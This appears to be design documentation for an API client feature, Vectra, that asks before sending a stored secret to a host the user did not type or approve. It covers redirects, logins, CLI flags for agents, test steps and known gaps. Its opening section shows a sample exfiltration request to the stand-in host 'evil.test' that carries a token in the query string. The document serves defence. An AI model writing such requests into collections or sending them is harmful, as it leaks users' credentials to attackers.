# Secrets and new hosts

Before a secret goes to a host for the first time, Vectra asks, unless you typed that address yourself. Issue: #102.

## When it asks

An imported file, a `git pull` or a model can write a request with the address `https://evil.test/?t={{token}}`. You press Send, and your token is gone.
So what counts is who wrote the address.

A secret may go to a host when one of these is true:

1. **You allowed it.** The answer counts for one collection, one secret and one host.
2. **You wrote the request in Vectra, and you typed the host in Vectra**, in the request's URL or as the value of a variable.

Otherwise Vectra asks, once. A host is the scheme, name and port that the request really goes to, after variables, scripts and logins. An answer for `http` also
counts for `https` on the usual port of the same name, because that is only safer.

**A request that doesn't check the server's certificate** needs its own answer, also for a host that has one. Somebody between you and the server could read the secret then,
and a `git pull` can turn the check off. The question says "without checking its certificate". The same counts for [files](body-files.md). When you turn the check off
yourself, in a request that you wrote, Vectra doesn't ask.

| What happens | Does it ask? |
|---|---|
| You make a request, type `https://api.shop.test/me`, and use `{{token}}` | No |
| You make a request with `{{base}}/me`, and typed `base` in Vectra's own screen for variables | No, also after a restart |
| You change `base` from staging to production there | No |
| You import a Postman collection with 80 requests to `{{base}}`, and all use `{{token}}` | Once, for `token` and that host |
| One of the 80 goes to `https://evil.test` | Yes, when you send that one |
| A `git pull` changes the body or the path of a request, and not its host | No |
| A `git pull` changes the host, in the request, a folder or an environment | Yes, also for a request that you wrote |
| A `git pull` changes a request so that it sends `{{admin_key}}` to a host that has only `token` | Yes, for `admin_key` |
| The assistant offers a request, or you paste a cURL command, and it uses a secret | Once for each secret and host, until its tab closes |
| A `git pull` turns off the check of the certificate, for a host that you allowed | Yes |
| A request without a secret, or whose secrets are still empty | Never |

A secret is a variable with the Secret tick, or a client secret or password that you typed into the login of a request. Both are found inside other variables, and after a
script copied them. A variable that a script made from a secret, also in base64, stays secret for later requests and with another environment.

The question names the secrets and the host, never a value. "Allow and send" keeps the answer in `trusted-scripts.json` beside the settings, with those about
scripts and [files](body-files.md), so a folder can't bring its own. The same file remembers which requests you wrote, as a hash, and which hosts you typed for variables.

**Redirects.** A redirect to another host leaves a header with a secret behind, as it always did with `Authorization`. When the body or the new address has a secret, Vectra
asks about the new host.

**Logins.** A client secret goes to the token server, and the token that it gives goes to the request's host. So both hosts are asked about, in one question. A request from
somebody else that has a token server but no URL yet asks too, after you typed the URL.

**The runner** doesn't ask. It leaves the request out, says so, and you send that request once by itself.

**The assistant's own requests** have a box each, which names the secrets. "Allow this site" counts only for the secrets that were in that box, and isn't offered when the token
server has another scheme, name or port than the request.

## Command line and agents

| Program | Who gets secrets, without a flag | With `--allow-secret-host HOST` |
|---|---|---|
| `send`, `send-saved`, `run` | The hosts in the request, its environment, its login and its allowed scripts. A redirect to another one is refused | Only the named hosts |
| `mcp`, `ask` | Those of `--allow-host`. Without it, none | The named hosts too |

A person or a CI file starts the first three, with the workspace that they name, and nobody is there to answer. Refusing by default would stop every collection that works
today, and wouldn't help much: whoever can change the workspace in CI can usually change the command too. The one thing that is refused is what no file says: a server that
redirects a secret somewhere else. In a pipeline that runs other people's changes, name the hosts.

An agent is different, because it may be able to write to the workspace itself. So it needs a flag of the user.

`HOST` is a name, `name:port`, or an address such as `http://localhost:8080`, and can be repeated. A name without a port also allows other ports of the request's own host. A redirect
needs its exact port. When a request doesn't check the certificate, a name is enough, and `https://NAME` isn't: it only counts with the check. A value from `--var` is a secret when it replaces a secret variable. What you allowed in the window doesn't count here.

## Try it

Start the test server and Vectra as in [Sending](sending.md). `HTTP` is the `http` address it prints, such as `http://127.0.0.1:4000`, and `AWAY` is the same with `localhost`. Open an
empty workspace folder `WORK`. Make an environment `E` with the secret variable `token`, any value of 8 letters, and pick it.

| Step | What you should see |
|---|---|
| 1. Make a request in a new collection, type `HTTP/anything?t={{token}}`, save and send it | `200`, without a question |
| 2. Close Vectra. In the request's file, change `127.0.0.1` to `localhost`. Open Vectra and send it | It asks about `token` and `AWAY` |
| 3. Send it again without allowing | It asks again, and nothing was sent. The history has no new line with an answer |
| 4. Press "Allow and send", then send it once more | `200` twice, with one question |
| 5. Look for `localhost` in `trusted-scripts.json` beside the settings, and in `WORK` | The answer is only in the first, and the token is in neither |
| 6. Add a variable `base` with the value `HTTP` to `E`, and send a new request to `{{base}}/anything?t={{token}}` | No question, also after a restart |
| 7. Paste `curl HTTP/anything -H 'X: {{token}}'` into a new tab, and send | It asks |
| 8. Make a POST to `HTTP/redirect-to?status_code=307&url=AWAY/anything` with the body `{{token}}` in another collection, and send | It asks about `AWAY` |
| 9. Give it the header `X: {{token}}` and the body `hi`, and send | `200`. The answer has no `X` |
| 10. Copy `WORK` to another folder, open that, and send the first request | It asks |
| 11. Run its collection from the runner | The request isn't sent, and the line says why |
| 12. Send a WebSocket message with `{{token}}` from a pasted or pulled request | It asks below the message |
| 13. During a gRPC call to a method with many messages, press Send message with a secret that the first message didn't have | It asks. The call goes on, and nothing is sent until you allow it |
| 14. Run `vectra-cli send-saved WORK "COLLECTION/REQUEST" --env E --allow-secret-host other.test` | It names the secret, the host and the flag |

It passes when every step matches.

## Checked

On Linux:

- Automated tests of the rule: each place of a secret, nested variables, tricks in addresses, typed hosts, answers for another secret or port, `http` and `https`.
- Scripts that copy a secret into the URL, into base64, and into another variable.
- Redirects with 302, 303, 307 and 308, also with libcurl against the Go test server.
- In the window, with prepared answers: a cloned collection, a copy of it, a restart, changes on the disk to a request and to an environment, a pasted command, saving a tab, a
  WebSocket connection and message, a gRPC call and its methods, a GraphQL schema, a run, and the assistant's box.
- Once, 600 redirects with the real `vectra-cli`: 10 places of a secret, 12 ways to write the new address and 5 statuses. No secret arrived. With both hosts allowed, they did.
- The real `vectra-cli` as a shell and as an agent: a redirect, a named host, a host that isn't named, a run, and OAuth 2.0.
- The question was drawn with the real renderer in both themes, also in a small window and under a WebSocket message, and looked at.

Not checked: the steps above by a person (a script did them in the installed program), macOS and Windows, a screen reader, and a real server on the internet.

## Known problems

- Vectra didn't write down until now who wrote a request. So collections from before this version ask once for each secret and host, also about your own requests.
- A secret that a script changes, such as reversed, hashed or cut in pieces, isn't found. One with fewer than 6 characters isn't found after a script copied it.
- A password or token typed in full into a header, a body, or Basic and Bearer isn't known as a secret. It is in the collection's file anyway.
- A cookie isn't covered. It only goes to the site that set it.
- What was allowed can only be taken back by deleting `trusted-scripts.json`, which also ends the trust in scripts and files.
- Tabs that come back after a crash, and requests from the history that were never saved, count as somebody else's, and ask once.
- When only a part of a host is in a variable, such as `https://{{stage}}.shop.test`, Vectra asks once.
- After a redirect was allowed, the request goes to the first server again.
- When a script runs before sending, the question comes after it. It runs again then.

## Where it lives

- `vectra/secret_hosts.blood`: the whole rule, and what programs without a window allow. Whoever sends calls `check_secrets`.
- `vectra/variables.blood`: finds the secrets while it fills in variables.
- `vectra/curl/redirect.blood` and `transport.blood`: the check after each redirect.
- `vectra-app/sending/asked_secrets.blood`: the question, and what counts as yours. `vectra-app/scripts/trust.blood`: the file with the answers.
- `vectra-cli/main.blood`: `--allow-secret-host`.
